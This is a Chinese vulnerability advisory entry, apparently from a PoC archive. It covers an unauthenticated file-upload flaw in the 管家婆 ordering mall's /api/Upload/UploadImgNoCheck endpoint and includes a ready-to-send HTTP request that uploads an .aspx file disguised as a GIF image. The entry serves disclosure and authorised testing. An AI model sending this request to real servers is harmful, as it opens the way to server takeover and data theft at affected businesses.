---
title: 管家婆商城 /api/Upload/UploadImgNoCheck 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 管家婆商城
published: '2024-12-06'
poc: Public
language: http
source: https://gobysec.net/updates#Chanjet-TPlus
biupoc_url: https://poc.biu.life/ti/JmJLVKQLbQPOoNSyNeDEDin3t8Cu9xSao98vNAghynWaPpM5yUOP3588iF14chZe0FfGtw_RhJj53N9x0O8MxUSgJg2zf34Dm97_Da0xNqPkYWhW0g
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%AE%A1%E5%AE%B6%E5%A9%86/%E7%AE%A1%E5%AE%B6%E5%A9%86%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8EUploadImgNoCheck%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.aqtd.com/nd.jsp?id=7929
- http://download.csdn.net/blog/column/10118303/144094593
- https://github.com/Nriver/wy876-POC
- https://cn-sec.com/archives/tag/%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8E
- https://gitea.com/Run0nceEx/POC
---

# 管家婆商城 /api/Upload/UploadImgNoCheck 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JmJLVKQLbQPOoNSyNeDEDin3t8Cu9xSao98vNAghynWaPpM5yUOP3588iF14chZe0FfGtw_RhJj53N9x0O8MxUSgJg2zf34Dm97_Da0xNqPkYWhW0g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：管家婆商城
- **收录日期**：2024-12-06
- **PoC 状态**：Public

## 描述

管家婆订货易在线商城是一款专为传统企业打造的B2B订货平台，帮助企业构建专属订货平台，支持PC商城、微信商城、小程序商城、APP商城以及H5触屏版商城，形成五网合一的全方位覆盖。系统的 /api/Upload/UploadImgNoCheck 接口存在文件上传漏洞，未经身份验证的攻击者可通过该漏洞上传恶意文件，导致服务器被控制、敏感信息泄露或进一步的攻击。

## PoC

```http
POST /api/Upload/UploadImgNoCheck?m_server_name=ShopUserImg HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 195
Content-Type: multipart/form-data; boundary=9463d22c3a07c1abba99eba6b392cc91
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

--9463d22c3a07c1abba99eba6b392cc91
Content-Disposition: form-data; name="Filedata"; filename="bpor8tnhz9.aspx"
Content-Type: image/jpeg

GIF89a
testxep
--9463d22c3a07c1abba99eba6b392cc91--
```

独立文件：[`pocs/2024/2024_管家婆商城-api-upload-uploadimgnocheck-文件上传漏洞.http`](../../pocs/2024/2024_管家婆商城-api-upload-uploadimgnocheck-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Chanjet-TPlus
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%AE%A1%E5%AE%B6%E5%A9%86/%E7%AE%A1%E5%AE%B6%E5%A9%86%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8EUploadImgNoCheck%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.aqtd.com/nd.jsp?id=7929
- http://download.csdn.net/blog/column/10118303/144094593
- https://github.com/Nriver/wy876-POC
- https://cn-sec.com/archives/tag/%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8E
- https://gitea.com/Run0nceEx/POC
